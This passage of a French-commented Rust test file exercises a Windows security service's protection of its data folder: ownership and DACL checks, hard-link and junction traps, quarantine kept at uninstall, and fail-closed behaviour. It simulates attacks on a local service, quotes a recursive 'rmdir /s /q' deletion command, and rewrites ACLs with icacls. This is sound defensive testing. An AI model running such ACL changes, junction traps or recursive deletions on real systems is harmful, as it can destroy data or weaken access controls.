/// absent (avant : la première écriture y mettait les valeurs par défaut)
#[test]
fn lot_a_fichier_non_charge_jamais_reecrit() {
    use crate::commun::{ecrire_suivi, lire_etat_de, non_charge, Lu};
    let d = dossier_test("lot-a-non-charge");
    let nom = "lot-a-non-charge.json";
    let f = d.join(nom);
    assert_eq!(lire_etat_de::<Vec<u32>>(nom, &f), Lu::Absent);
    assert!(!non_charge(nom));
    std::fs::write(&f, b"{ mal forme").unwrap();
    assert!(matches!(lire_etat_de::<Vec<u32>>(nom, &f), Lu::NonCharge(_)));
    assert!(non_charge(nom));
    assert!(ecrire_suivi(nom, &f, &vec![0u32]).is_err(), "réécriture refusée");
    assert_eq!(std::fs::read(&f).unwrap(), b"{ mal forme", "fichier légitime intact");
    std::fs::write(&f, b"[5]").unwrap();
    assert_eq!(lire_etat_de::<Vec<u32>>(nom, &f), Lu::Valeur(vec![5]));
    assert!(!non_charge(nom), "chargé : de nouveau inscriptible");
    assert!(ecrire_suivi(nom, &f, &vec![6u32]).is_ok());
    assert_eq!(std::fs::read(&f).unwrap(), b"[6]");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot_a_configuration_non_chargee_et_san014() {
    use crate::moniteur::configuration_non_chargee_selon;
    assert!(configuration_non_chargee_selon(true, false));
    assert!(!configuration_non_chargee_selon(true, true), "en échec de la protection, INT-001 le dit déjà");
    assert!(!configuration_non_chargee_selon(false, false));
    let mut s = crate::sante::Sante::default();
    assert!(s.observer_config(false, 0).is_none());
    let a = s.observer_config(true, 10).expect("constat dès l'état vu");
    assert_eq!(a.regle, crate::regles::SAN_014);
    assert!(s.observer_config(true, 100).is_none(), "pas avant 24 h");
    assert!(s.observer_config(true, 10 + crate::sante::RAPPEL_S).is_some(), "rappel après 24 h");
    assert!(s.observer_config(false, 200_000).is_none());
    assert!(s.observer_config(true, 200_010).is_some(), "nouvel épisode aussitôt");
    // Les commandes qui réécrivent config.json refusent (structure : chaque garde d'échec de la protection en a une)
    let source = include_str!("moniteur.rs");
    assert_eq!(source.matches("if let Some(r) = refus_config_non_chargee() {").count(), 9);
    assert!(source.contains("config: charger_config(),"));
    assert!(source.contains("if configuration_non_chargee() {\n        return Err(CONFIG_NON_CHARGEE.into());")
        || source.contains("if configuration_non_chargee() {\r\n        return Err(CONFIG_NON_CHARGEE.into());"));
}

/// C-1 : décision unique « racine sûre ? » ; en service, rien n'est écrit sous une racine non vérifiée
#[test]
fn lot_a_racine_non_verifiee_aucune_ecriture() {
    use crate::commun::{dans_le_dossier, ecriture_permise};
    assert!(ecriture_permise(false, false), "hors service (tests, console) : pas de contrôle");
    assert!(!ecriture_permise(true, false), "service, racine non vérifiée : rien");
    assert!(ecriture_permise(true, true));
    let r = std::path::Path::new(r"C:\ProgramData\deR4Tizer");
    assert!(dans_le_dossier(r, r));
    assert!(dans_le_dossier(std::path::Path::new(r"c:\programdata\DER4TIZER\siem\x.jsonl"), r));
    assert!(!dans_le_dossier(std::path::Path::new(r"C:\ProgramData\deR4Tizer.ecarte-x\a"), r));
    assert!(!dans_le_dossier(std::path::Path::new(r"C:\ProgramData"), r));
    // Journal et écritures passent par cette décision ; le service ne démarre la surveillance qu'une racine sûre
    let commun = include_str!("commun.rs");
    assert!(commun.contains("if !racine_sure() {\r\n        crate::natif::journal_evenements(&propre, false);")
        || commun.contains("if !racine_sure() {\n        crate::natif::journal_evenements(&propre, false);"));
    assert!(commun.contains("if dans_le_dossier(f, dossier()) && !racine_sure() {"));
    let main = include_str!("main.rs");
    assert!(main.contains("if !protection::securiser() {"));
    let i = main.find("if !protection::securiser() {").unwrap();
    assert!(main.find("moniteur::Moniteur::demarrer(false)").unwrap() > i, "surveillance démarrée après une racine sûre");
    let protection = include_str!("protection.rs");
    assert!(!protection.contains("poser_droits(commun::dossier()"), "plus de pose de droits de la racine par le chemin");
    assert!(protection.contains("crate::natif::poser_droits_handle(&f, &sddl_racine(lecteurs))"));
}

/// Audit de #287, S287-01 : toute écriture directe passe par la garde de la racine (commun::ecrire_fichier,
/// creer_dossiers, ouvrir_pour_ecrire ; natif::ecrire_fichier_protege, copier_protege_depuis et creer_dossier_protege la
/// consultent aussi). Structure : aucun module n'écrit par std::fs, sauf la liste justifiée ci-dessous (hors du dossier
/// de données) ; commun.rs et natif.rs portent la garde elle-même
#[test]
fn lot_a_ecritures_directes_par_la_garde() {
    use crate::commun::ecriture_directe_permise;
    let r = std::path::Path::new(r"C:\ProgramData\deR4Tizer");
    assert!(!ecriture_directe_permise(std::path::Path::new(r"C:\ProgramData\deR4Tizer\sauvegardes\hosts-1.bak"), r, false), "sous la racine non sûre : refusé");
    assert!(ecriture_directe_permise(std::path::Path::new(r"C:\ProgramData\deR4Tizer\sauvegardes\hosts-1.bak"), r, true));
    assert!(ecriture_directe_permise(r, r, false), "la racine elle-même (création par protection.rs, vérifiée ensuite par handle)");
    assert!(ecriture_directe_permise(std::path::Path::new(r"C:\Windows\System32\drivers\etc\hosts"), r, false), "hors du dossier");
    // Écritures directes admises : hors du dossier de données
    let admis: &[(&str, &str)] = &[
        ("blocage.rs", "fs::File::create(&tmp)"),                        // fichier hosts, System32\drivers\etc
        ("gpo.rs", "fs::OpenOptions::new().write(true).create_new(true).open(&voisin)"), // GPO locale, System32\GroupPolicy
        ("gpo.rs", "fs::OpenOptions::new().write(true).truncate(true).open(chemin)"),    // idem
        ("gpo.rs", "fs::OpenOptions::new().write(true).open(&copie)"),                   // idem (copie de l'original, D-17)
    ];
    let dossier = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    let mut ecarts = Vec::new();
    for e in std::fs::read_dir(&dossier).unwrap().flatten() {
        let nom = e.file_name().to_string_lossy().to_string();
        if !nom.ends_with(".rs") || ["commun.rs", "natif.rs", "tests.rs", "tests_detection.rs"].contains(&nom.as_str()) {
            continue;
        }
        let source = std::fs::read_to_string(e.path()).unwrap().replace("\r\n", "\n");
        for (i, ligne) in source.lines().enumerate() {
            let suite: String = source.lines().skip(i).take(2).collect::<Vec<_>>().join(" ");
            let ecrit = ligne.contains("fs::write(") || ligne.contains("create_dir_all(") || ligne.contains("fs::create_dir(")
                || ligne.contains("File::create(")
                || (ligne.contains("OpenOptions::new()") && !ligne.contains("ouvrir_pour_ecrire(")
                    && (suite.contains(".write(true)") || suite.contains(".append(true)") || suite.contains(".create(true)")));
            if ecrit && !admis.iter().any(|(f, motif)| *f == nom && ligne.contains(motif)) {
                ecarts.push(format!("{nom}:{} : {}", i + 1, ligne.trim()));
            }
        }
    }
    assert!(ecarts.is_empty(), "écritures directes hors de la garde : {ecarts:#?}");
    let natif = include_str!("natif.rs");
    assert_eq!(natif.matches("crate::commun::garde_racine(").count(), 3, "ecrire_fichier_protege, copier_protege_depuis, creer_dossier_protege");
}

/// Nom du dossier écarté imprévisible (audit du 2026-11-23) : date et identifiant unique
#[test]
fn lot_a_nom_du_dossier_ecarte_imprevisible() {
    use crate::protection::nom_ecarte;
    let a = nom_ecarte("2026-11-23 10:00:00", &crate::commun::nouvel_id());
    let b = nom_ecarte("2026-11-23 10:00:00", &crate::commun::nouvel_id());
    assert_ne!(a, b, "deux écarts à la même seconde : deux noms");
    assert!(a.starts_with("deR4Tizer.ecarte-2026-11-23-10-00-00-"), "{a}");
    assert!(!a.contains(':') && !a.contains(' '));
    assert!(include_str!("protection.rs").contains("nom_ecarte(&commun::maintenant(), &commun::nouvel_id())"));
}

#[test]
fn lot1_tri_au_demarrage_proprietaire_non_verifie_ecarte() {
    use crate::protection::{trier_element, Tri};
    assert_eq!(trier_element(false, Some(true)), Tri::Garder);
    assert_eq!(trier_element(false, Some(false)), Tri::Ecarter, "compte standard");
    // Revue de la PR 1 : un compte standard pose une DACL vide sur son fichier, SYSTEM ne lit plus le
    // propriétaire ; garder le fichier le ferait blanchir par la prise de possession qui suit
    assert_eq!(trier_element(false, None), Tri::Ecarter, "propriétaire illisible");
    for p in [Some(true), Some(false), None] {
        assert_eq!(trier_element(true, p), Tri::SupprimerLien, "un lien est supprimé quel que soit son propriétaire");
    }
}

/// C-2 : au tri, un fichier à plusieurs liens physiques est écarté quel que soit son propriétaire ; première prise en
/// charge : tout est mis de côté
#[test]
fn lot_a_tri_liens_physiques_et_premiere_prise_en_charge() {
    use crate::protection::{premiere_prise_en_charge, trier_element_liens, Tri};
    assert_eq!(trier_element_liens(false, Some(true), Some(1)), Tri::Garder);
    assert_eq!(trier_element_liens(false, Some(true), Some(2)), Tri::Ecarter, "lien dur");
    assert_eq!(trier_element_liens(false, Some(true), None), Tri::Ecarter, "nombre de liens illisible");
    assert_eq!(trier_element_liens(true, Some(true), Some(2)), Tri::SupprimerLien);
    // Marqueur absent : etat.json de confiance (version précédente) : reprise ; sinon première prise en charge
    assert!(premiere_prise_en_charge(None, false));
    assert!(!premiere_prise_en_charge(None, true));
    assert!(premiere_prise_en_charge(Some(false), true), "démarrage interrompu : reprise de la première prise en charge");
    assert!(!premiere_prise_en_charge(Some(true), false));
    // « ecartes » : mis de côté à la première prise en charge sans marqueur ; à la reprise (marqueur « à faire »), créé par le
    // service, jugé sur son propriétaire et gardé (CI de #288 : contenu remis de côté, imbriqué)
    use crate::protection::ecartes_juge_au_proprietaire;
    assert!(!ecartes_juge_au_proprietaire(true, None));
    assert!(ecartes_juge_au_proprietaire(true, Some(false)), "reprise : ecartes du premier passage gardé");
    assert!(ecartes_juge_au_proprietaire(false, None) && ecartes_juge_au_proprietaire(false, Some(true)));
    assert!(include_str!("protection.rs").contains("preparer_quarantaine_avec(&quarantaine, if ecartes_juge_au_proprietaire(premiere, marqueur) { proprietaire } else { de_confiance })?;"));
    // Vrai dossier : fichier à deux liens physiques (propriétaire de confiance) écarté, fichier à un lien gardé
    let d = dossier_test("lot-a-tri-liens");
    std::fs::write(d.join("seul.json"), b"1").unwrap();
    std::fs::write(d.join("double.json"), b"2").unwrap();
    std::fs::hard_link(d.join("double.json"), d.join("autre-nom.json")).unwrap();
    let mut ecartes = Vec::new();
    crate::protection::trier_avec(&d, &d, &d.join("ecartes"), &mut ecartes, &|_| Some(true));
    assert!(d.join("seul.json").exists(), "{ecartes:?}");
    assert!(!d.join("double.json").exists() && !d.join("autre-nom.json").exists(), "{ecartes:?}");
    assert_eq!(ecartes.iter().filter(|e| !e.contains("IMPOSSIBLE")).count(), 2, "{ecartes:?}");
    // Le marqueur de prise en charge n'est jamais trié
    std::fs::write(d.join(crate::protection::MARQUEUR), b"{}").unwrap();
    let mut ecartes = Vec::new();
    crate::protection::trier_avec(&d, &d, &d.join("ecartes"), &mut ecartes, &|_| Some(false));
    assert!(d.join(crate::protection::MARQUEUR).exists(), "{ecartes:?}");
    assert!(!d.join("seul.json").exists(), "première prise en charge : tout le reste mis de côté");
    let _ = std::fs::remove_dir_all(&d);
}

/// Audit du 2026-11-23, A-4-3 : la désinstallation sans GARDER_DONNEES garde une quarantaine non vide (copies, index,
/// marqueur), réservée à SYSTEM et aux administrateurs, et le dit ; une quarantaine vide, ou dont les droits ne se
/// vérifient pas, part avec le reste. Décisions pures, puis suppression réelle sur un dossier d'essai (jonction vers un
/// canari comprise, jamais traversée). La pose des droits en SYSTEM se vérifie dans le scénario 3b (CI) et en VM
#[test]
fn a43_quarantaine_gardee_a_la_desinstallation() {
    use crate::natif::{Ace, Securite};
    use crate::protection::{copie_a_garder, garde_a_la_racine, reserve_systeme_admins, texte_desinstallation, MARQUEUR, SID_ADMINISTRATEURS, SID_SYSTEME};
    let ace = |sid: &str, autorise: bool, masque: u32| Ace { autorise, masque, sid: sid.into(), heritage_seul: false };
    let s = |proprietaire: &str, aces: Vec<Ace>| Securite { proprietaire: proprietaire.into(), protege: true, aces, ace_inconnue: false };
    let ok = s(SID_SYSTEME, vec![ace(SID_SYSTEME, true, 0x1f01ff), ace(SID_ADMINISTRATEURS, true, 0x1f01ff)]);
    assert!(reserve_systeme_admins(&ok));
    assert!(reserve_systeme_admins(&s(SID_ADMINISTRATEURS, vec![ace(SID_SYSTEME, true, 0x1f01ff), ace("S-1-5-11", false, 0x1f01ff)])), "un refus ne donne rien");
    assert!(!reserve_systeme_admins(&s(SID_SYSTEME, vec![ace(SID_SYSTEME, true, 0x1f01ff), ace("S-1-5-21-1-2-3-1001", true, 0x1200a9)])), "un lecteur, même en lecture seule");
    assert!(!reserve_systeme_admins(&s("S-1-5-21-1-2-3-1001", vec![ace(SID_SYSTEME, true, 0x1f01ff)])), "propriétaire d'un compte standard");
    assert!(!reserve_systeme_admins(&Securite { ace_inconnue: true, ..ok.clone() }), "entrée inconnue");
    assert!(!reserve_systeme_admins(&s(SID_SYSTEME, vec![ace("S-1-1-0", true, 0x1000_0000)])), "DACL absente (accès total à Tout le monde)");
    // Copie gardée : fichier ordinaire à un seul lien physique ; lien, dossier, lien dur ou nombre illisible : non
    assert!(copie_a_garder(false, true, Some(1)));
    assert!(!copie_a_garder(true, true, Some(1)) && !copie_a_garder(false, false, Some(1)));
    assert!(!copie_a_garder(false, true, Some(2)) && !copie_a_garder(false, true, None));
    // Noms épargnés à la racine : seulement quand la quarantaine est gardée
    for n in ["quarantaine", "Quarantaine", "quarantaine.json", MARQUEUR] {
        assert!(garde_a_la_racine(n, true), "{n}");
        assert!(!garde_a_la_racine(n, false), "{n}");
    }
    for n in ["journal.txt", "secrets", "etat.json", "config.json", "ecartes", "quarantaine.json.tmp", "quarantaine2"] {
        assert!(!garde_a_la_racine(n, true), "{n}");
    }
    // Compte rendu : ce qui est gardé, où, comment restaurer et comment supprimer ; ou pourquoi rien n'est gardé
    use crate::protection::QuarantaineGardee as G;
    let r = r"C:\ProgramData\deR4Tizer";
    let t = texte_desinstallation(r, &Ok(G { copies: 3, en_clair: 0 }));
    assert!(t.contains(r"3 copie(s) gardée(s) dans C:\ProgramData\deR4Tizer\quarantaine") && t.contains("quarantaine.json"), "{t}");
    assert!(t.contains("SYSTEM et aux administrateurs") && t.contains("réinstaller") && t.contains("rmdir /s /q") && t.contains("contenu encodé"), "{t}");
    assert!(!texte_desinstallation(r, &Ok(G::default())).contains("quarantaine"), "rien à garder : rien à dire");
    let e = texte_desinstallation(r, &Err("droits refusés".into()));
    assert!(e.contains("quarantaine COMPRISE") && e.contains("droits refusés"), "{e}");
    // S301-05 : « encodé » n'est dit que si c'est vrai ; une copie d'avant la 4.3 en clair est signalée
    let c = texte_desinstallation(r, &Ok(G { copies: 3, en_clair: 1 }));
    assert!(!c.contains("contenu encodé") && c.contains("1 copie(s) d'avant la version 4.3") && c.contains("en clair"), "{c}");
    // S301-01, S301-03 : jamais de prise de possession ; liens physiques relus sur le handle ; DACL seule posée
    use crate::protection::{decider_reservation as dr, Reservation};
    let large = s(SID_SYSTEME, vec![ace(SID_SYSTEME, true, 0x1f01ff), ace("S-1-5-21-1-2-3-1001", true, 0x1200a9)]);
    assert_eq!(dr(Some(&ok), true, Some(1)), Reservation::Faite);
    assert_eq!(dr(Some(&ok), false, None), Reservation::Faite, "dossier : liens sans objet");
    assert_eq!(dr(Some(&large), true, Some(1)), Reservation::PoserDacl);
    assert!(matches!(dr(Some(&s("S-1-5-21-1-2-3-1001", vec![ace(SID_SYSTEME, true, 0x1f01ff)])), true, Some(1)), Reservation::Refus(_)), "propriétaire standard : refus, pas de prise de possession");
    assert!(matches!(dr(Some(&s("S-1-5-21-1-2-3-1001", vec![ace(SID_SYSTEME, true, 0x1f01ff)])), false, Some(1)), Reservation::Refus(_)));
    assert!(matches!(dr(Some(&ok), true, Some(2)), Reservation::Refus(_)) && matches!(dr(Some(&ok), true, None), Reservation::Refus(_)), "lien dur ou nombre illisible");
    assert!(matches!(dr(None, true, Some(1)), Reservation::Refus(_)), "droits illisibles");
    let pr = include_str!("protection.rs").replace("\r\n", "\n");
    let rs = &pr[pr.find("fn reserver(p: &Path, dossier: bool)").unwrap()..];
    let rs = &rs[..rs.find("\n}\n").unwrap()];
    assert!(rs.contains("crate::natif::nombre_de_liens(&f)") && !rs.contains("SDDL_QUARANTAINE") && !rs.contains("SDDL_DOSSIER"), "DACL seule, liens lus sur le handle");
    for d in ["const DACL_GARDE_DOSSIER: &str = \"D:", "const DACL_GARDE_FICHIER: &str = \"D:"] {
        assert!(pr.contains(d), "{d} : aucun propriétaire dans le SDDL posé");
    }
    // S301-02 : non-copies supprimées avant la pose des droits du dossier
    let gq = &pr[pr.find("fn garder_la_quarantaine(").unwrap()..];
    let gq = &gq[..gq.find("\n}\n").unwrap()];
    assert!(gq.find("fs::remove_dir_all(&p)").unwrap() < gq.find("reserver(&q, true)?;").unwrap());
    // Câblage : garde décidée avant la suppression, avec les droits de la racine déjà posés ; dite hors de la sortie
    let p = include_str!("protection.rs").replace("\r\n", "\n");
    let v = &p[p.find("pub fn vider_racine()").unwrap()..];
    let v = &v[..v.find("\n}\n").unwrap()];
    let (droits, garde, vider) = (v.find("poser_droits_handle(&f, SDDL_DOSSIER)").unwrap(), v.find("garder_la_quarantaine(racine)").unwrap(), v.find("vider_contenu(racine, &|nom| garde_a_la_racine(nom, gardee))").unwrap());
    assert!(droits < garde && garde < vider);
    assert!(v.contains("let gardee = matches!(garde, Ok(g) if g.copies > 0);"));
    let m = include_str!("main.rs").replace("\r\n", "\n");
    assert!(m.contains("Ok((texte, true)) => {\n                println!(\"{texte}\");\n                natif::journal_evenements(&texte, false);\n                natif::compte_rendu_systeme(\"deR4Tizer-desinstallation\", &texte);"));
    // Suppression réelle : les seuls noms épargnés restent, la jonction est supprimée seule, le canari est intact
    let d = dossier_test("a43-vider");
    let canari = dossier_test("a43-canari");
    std::fs::write(canari.join("temoin.txt"), b"canari").unwrap();
    std::fs::create_dir_all(d.join("quarantaine")).unwrap();
    std::fs::write(d.join("quarantaine").join("x.quarantaine"), b"D4TQ").unwrap();
    for f in ["quarantaine.json", MARQUEUR, "journal.txt", "etat.json"] {
        std::fs::write(d.join(f), b"[]").unwrap();
    }
    std::fs::create_dir_all(d.join("secrets")).unwrap();
    std::fs::write(d.join("secrets").join("jeton"), b"s").unwrap();
    let jonction = d.join("lien");
    let mk = std::process::Command::new("cmd.exe").args(["/c", "mklink", "/J"]).arg(&jonction).arg(&canari).output().unwrap();
    assert!(mk.status.success(), "{}", String::from_utf8_lossy(&mk.stderr));
    let restes = crate::protection::vider_contenu(&d, &|n| garde_a_la_racine(n, true));
    assert!(restes.is_empty(), "{restes:?}");
    let mut noms: Vec<String> = std::fs::read_dir(&d).unwrap().flatten().map(|e| e.file_name().to_string_lossy().to_string()).collect();
    noms.sort();
    assert_eq!(noms, vec![MARQUEUR.to_string(), "quarantaine".to_string(), "quarantaine.json".to_string()]);
    assert!(d.join("quarantaine").join("x.quarantaine").exists());
    assert_eq!(std::fs::read(canari.join("temoin.txt")).unwrap(), b"canari", "jonction jamais traversée");
    // Quarantaine non gardée : tout part
    assert!(crate::protection::vider_contenu(&d, &|n| garde_a_la_racine(n, false)).is_empty());
    assert_eq!(std::fs::read_dir(&d).unwrap().count(), 0);
    let _ = std::fs::remove_dir_all(&d);
    let _ = std::fs::remove_dir_all(&canari);
}

#[test]
fn lot1_echec_du_demarrage_non_leve_par_la_verification_horaire() {
    use crate::protection::combiner;
    // Constaté sur le poste : un dossier piégé impossible à écarter mettait la protection en échec, puis la
    // première vérification horaire (racine seule, conforme) levait l'échec dans la même seconde
    let e = Some("un élément d'un autre propriétaire n'a pas pu être écarté".to_string());
    assert!(combiner(e.clone(), Ok(())).is_err());
    assert!(combiner(e, Err("autre".into())).is_err());
    assert!(combiner(None, Ok(())).is_ok());
    assert!(combiner(None, Err("droits de la racine".into())).is_err());
}

#[test]
fn lot1_dacl_vide_proprietaire_illisible() {
    // Ce que voit le service sur un fichier à DACL vide dont il n'est pas propriétaire : lecture des droits
    // impossible. Hors élévation, le propriétaire (le compte du test) garde READ_CONTROL : on vérifie au moins
    // que la DACL vide est bien posée et que la décision ne s'appuie pas sur un None.
    use crate::natif::{lire_securite, poser_droits};
    let d = std::env::temp_dir().join(format!("der4tizer-dacl-vide-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("config.json");
    std::fs::write(&f, b"{}").unwrap();
    let proprietaire = lire_securite(&f).unwrap().proprietaire;
    poser_droits(&f, &format!("O:{proprietaire}D:P")).unwrap();
    if let Some(s) = lire_securite(&f) {
        assert!(s.protege && s.aces.is_empty(), "DACL vide : {:?}", s.aces);
    }
    assert!(std::fs::read(&f).is_err(), "plus personne ne lit le contenu");
    // Remise des droits pour nettoyer : le propriétaire garde le droit de réécrire la DACL (pas de changer
    // le propriétaire, d'où icacls et non poser_droits)
    assert!(crate::protection::icacls(&[&f.to_string_lossy(), "/grant", &format!("*{proprietaire}:F")]));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1_fichier_cree_avec_ses_droits_et_dacl_remplacee() {
    use crate::natif::{ecrire_fichier_protege, lire_securite, poser_droits};
    let d = std::env::temp_dir().join(format!("der4tizer-lot1-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    // Le test tourne sans élévation : le compte du test garde ses droits (le service, lui, est SYSTEM)
    let utilisateur = lire_securite(&d).unwrap().proprietaire;
    assert!(utilisateur.starts_with("S-1-5-"), "{utilisateur}");
    let sddl = format!("D:P(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;{utilisateur})");
    // Fichier créé directement avec une DACL protégée, rien d'hérité du dossier
    let f = d.join("jeton.txt");
    ecrire_fichier_protege(&f, b"abc", &sddl).unwrap();
    let s = lire_securite(&f).expect("droits lisibles");
    assert!(s.protege);
    // Comptes distincts : en CI, le test tourne en administrateur élevé et le compte du test est alors
    // Administrateurs lui-même (Windows fusionne les deux entrées)
    let sids: std::collections::BTreeSet<_> = s.aces.iter().filter(|a| a.autorise).map(|a| a.sid.clone()).collect();
    let attendu: std::collections::BTreeSet<_> = ["S-1-5-18".to_string(), "S-1-5-32-544".into(), utilisateur.clone()].into();
    assert_eq!(sids, attendu);
    // Remplacement d'un fichier existant : toujours protégé, contenu remplacé
    ecrire_fichier_protege(&f, b"defg", &sddl).unwrap();
    assert!(lire_securite(&f).unwrap().protege);
    assert_eq!(std::fs::read(&f).unwrap(), b"defg");
    // poser_droits remplace TOUTE la DACL : une entrée « Utilisateurs : modification » ne survit pas
    assert!(crate::protection::icacls(&[&d.to_string_lossy(), "/grant", "*S-1-5-32-545:(OI)(CI)M"]));
    assert!(lire_securite(&d).unwrap().aces.iter().any(|a| a.sid == "S-1-5-32-545"));
    poser_droits(&d, &format!("O:{utilisateur}D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;{utilisateur})")).unwrap();
    let s = lire_securite(&d).unwrap();
    assert!(s.protege && !s.ace_inconnue);
    assert!(!s.aces.iter().any(|a| a.sid == "S-1-5-32-545"), "entrée étrangère retirée : {:?}", s.aces);
    assert!(poser_droits(&d, "D:P(A;;FA;;;SY").is_err(), "SDDL invalide : erreur, rien de posé");
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ lot 1, seconde relecture de la PR 1

#[test]
fn lot1_mise_de_cote_ratee_jamais_de_confiance() {
    // Relecture : un fichier piégé tenu ouvert sans partage de suppression pendant le démarrage ne doit pas
    // changer de propriétaire, sinon il serait gardé (et chargé) au démarrage suivant
    use crate::natif::{lire_securite, renommer_par_handle};
    use crate::protection::{trier_element, Tri};
    use std::os::windows::fs::OpenOptionsExt;
    let d = std::env::temp_dir().join(format!("der4tizer-tenu-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(d.join("ecartes")).unwrap();
    let f = d.join("lecteurs.json");
    std::fs::write(&f, b"[]").unwrap();
    let avant = lire_securite(&f).unwrap();
    {
        // Ouvert en lecture, partage en lecture seule : ni écriture ni suppression partagées
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0x1).open(&f).unwrap();
        assert!(renommer_par_handle(&f, &d.join("ecartes").join("x-lecteurs.json")).is_err(), "fichier tenu : déplacement impossible");
        let apres = lire_securite(&f).unwrap();
        assert_eq!(apres.proprietaire, avant.proprietaire, "aucune prise de possession");
        assert_eq!(apres.aces, avant.aces, "droits inchangés");
    }
    // Propriétaire inchangé, donc toujours non vérifié pour le service : écarté au démarrage suivant
    for p in [Some(false), None] {
        assert_eq!(trier_element(false, p), Tri::Ecarter);
    }
    // Une fois relâché, le déplacement par handle réussit, sans changer propriétaire ni droits
    let dest = d.join("ecartes").join("x-lecteurs.json");
    renommer_par_handle(&f, &dest).unwrap();
    assert!(!f.exists() && dest.exists());
    assert_eq!(lire_securite(&dest).unwrap().proprietaire, avant.proprietaire);
    // Un dossier se déplace aussi
    std::fs::create_dir_all(d.join("piege")).unwrap();
    renommer_par_handle(&d.join("piege"), &d.join("ecartes").join("x-piege")).unwrap();
    assert!(d.join("ecartes").join("x-piege").is_dir());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1_privilege_de_restauration_limite_a_l_appel() {
    use crate::natif::avec_privilege_restauration;
    // Hors élévation, le privilège n'est pas dans le jeton : refus, et f n'est pas exécutée. En CI (élevé),
    // il est accordé le temps de l'appel. Dans les deux cas, le fil revient à son jeton.
    let mut appele = false;
    match avec_privilege_restauration(|| appele = true) {
        Ok(()) => assert!(appele),
        Err(e) => {
            assert!(!appele, "f ne doit pas s'exécuter sans le privilège");
            assert!(e.contains("privilège") || e.contains("jeton"), "{e}");
        }
    }
    // Rappel immédiat : pas d'emprunt de jeton resté actif (un second ImpersonateSelf réussit pareil)
    let r2 = avec_privilege_restauration(|| 1);
    assert_eq!(r2.is_ok(), appele);
}

/// Lot 5 : après un emprunt d'identité ou un privilège activé sur le fil, un retour à l'identité du service
/// impossible (RevertToSelf en échec) arrête le service, dans les deux fonctions qui empruntent
#[test]
fn lot5_retour_a_soi_impossible_arret() {
    use crate::natif::retour_ou_arret;
    let mut arrete = false;
    retour_ou_arret(Err("refusé".to_string()), "essai", |_| arrete = true);
    assert!(arrete, "échec du retour : arrêt");
    let mut arrete = false;
    retour_ou_arret(Ok(()), "essai", |_| arrete = true);
    assert!(!arrete, "retour réussi : pas d'arrêt");
    let natif = include_str!("natif.rs");
    assert!(!natif.contains("let _ = RevertToSelf()"), "un échec de RevertToSelf est ignoré quelque part");
}

/// Lot 5 : en échec de la protection du dossier, aucune réponse automatique alimentée par les fichiers du dossier
/// (listes de menaces, règles IDS) : ni blocage automatique, ni IPS ; hors échec, rien ne change
#[test]
fn lot5_reponses_automatiques_jamais_en_echec_ferme() {
    use crate::ids::blocage_ips;
    use crate::tests::blocage_automatique;
    let niveau3 = crate::menaces::Correspondance { source: "essai".into(), haute: true, auto: true };
    let autre = crate::menaces::Correspondance { source: "essai".into(), haute: true, auto: false };
    assert!(blocage_automatique(&niveau3, true, false, false));
    assert!(!blocage_automatique(&niveau3, true, false, true), "échec fermé : pas de blocage automatique");
    assert!(!blocage_automatique(&autre, true, false, false), "confiance haute, source hors du niveau 3");
    assert!(!blocage_automatique(&niveau3, false, false, false), "réglage désactivé");
    assert!(!blocage_automatique(&niveau3, true, true, false), "déjà bloquée");
    assert!(blocage_ips(true, true, "drop", 3, true, false));
    assert!(blocage_ips(true, true, "alert", 1, true, false), "priorité 1");
    assert!(!blocage_ips(true, true, "drop", 3, true, true), "échec fermé : pas de blocage IPS");
    assert!(!blocage_ips(false, true, "drop", 3, true, false), "IPS désactivé");
    assert!(!blocage_ips(true, false, "drop", 3, true, false), "adresse non publique");
    assert!(!blocage_ips(true, true, "alert", 2, true, false), "ni drop, ni reject, ni priorité 1");
    assert!(!blocage_ips(true, true, "drop", 3, false, false), "connexion non établie (source usurpable)");
}

/// Lot 5 : les fichiers du dossier de données que le service télécharge lui-même (listes de menaces, règles IDS,
/// LOLDrivers, JA3) et les événements du SIEM sont lus par commun (propriétaire contrôlé), jamais directement
#[test]
fn lot5_lectures_du_dossier_par_commun() {
    for (module, source) in [("menaces.rs", include_str!("menaces.rs")), ("ids.rs", include_str!("ids.rs")),
                             ("dpi.rs", include_str!("dpi.rs")), ("siem.rs", include_str!("siem.rs"))] {
        for interdit in ["fs::read_to_string(", "fs::File::open(", "fs::read("] {
            assert!(!source.contains(interdit), "{module} lit directement ({interdit})");
        }
    }
    let hygiene = include_str!("hygiene.rs");
    let loldrivers = &hygiene[hygiene.find("loldrivers.json").expect("loldrivers.json")..];
    // Fin de la fonction (« \n} » : valable avec des fins de ligne LF comme CRLF)
    let fonction = &loldrivers[..loldrivers.find("\n}").unwrap_or(loldrivers.len())];
    assert!(!fonction.contains("fs::read_to_string("), "hygiene.rs lit loldrivers.json directement");
}

#[test]
fn lot1_lisible_en_echec_liste_d_autorisation() {
    use crate::commun::lisible_en_echec;
    for oui in ["geoip\\afrinic.txt", "GeoIP/ripencc.txt", "alertes.json", "incidents.json", "journal.txt"] {
        assert!(lisible_en_echec(oui), "{oui}");
    }
    for non in ["config.json", "lecteurs.json", "apprentissage.json", "blocages.json", "quarantaine.json",
                "secrets\\notifications.json", "secrets\\leurres-noms.json", "api-jeton.txt", "baseline-sauvegarde.json",
                "executables.json", "extensions-connues.json", "ecoutes-connues.json", "peripheriques-connus.json",
                "geoip\\sous\\x.txt", "geoip\\", "geoip\\x.json", "..\\config.json", "", "alertes.json\\x",
                // Lot 5 : le cache DNS n'est plus lu en échec fermé
                "dns.json"] {
        assert!(!lisible_en_echec(non), "{non}");
    }
}

#[test]
fn lot1_alerte_critique_locale_en_echec() {
    let a = crate::protection::alerte_echec("un élément d'un autre propriétaire n'a pas pu être écarté");
    assert_eq!(a.niveau, "Critique");
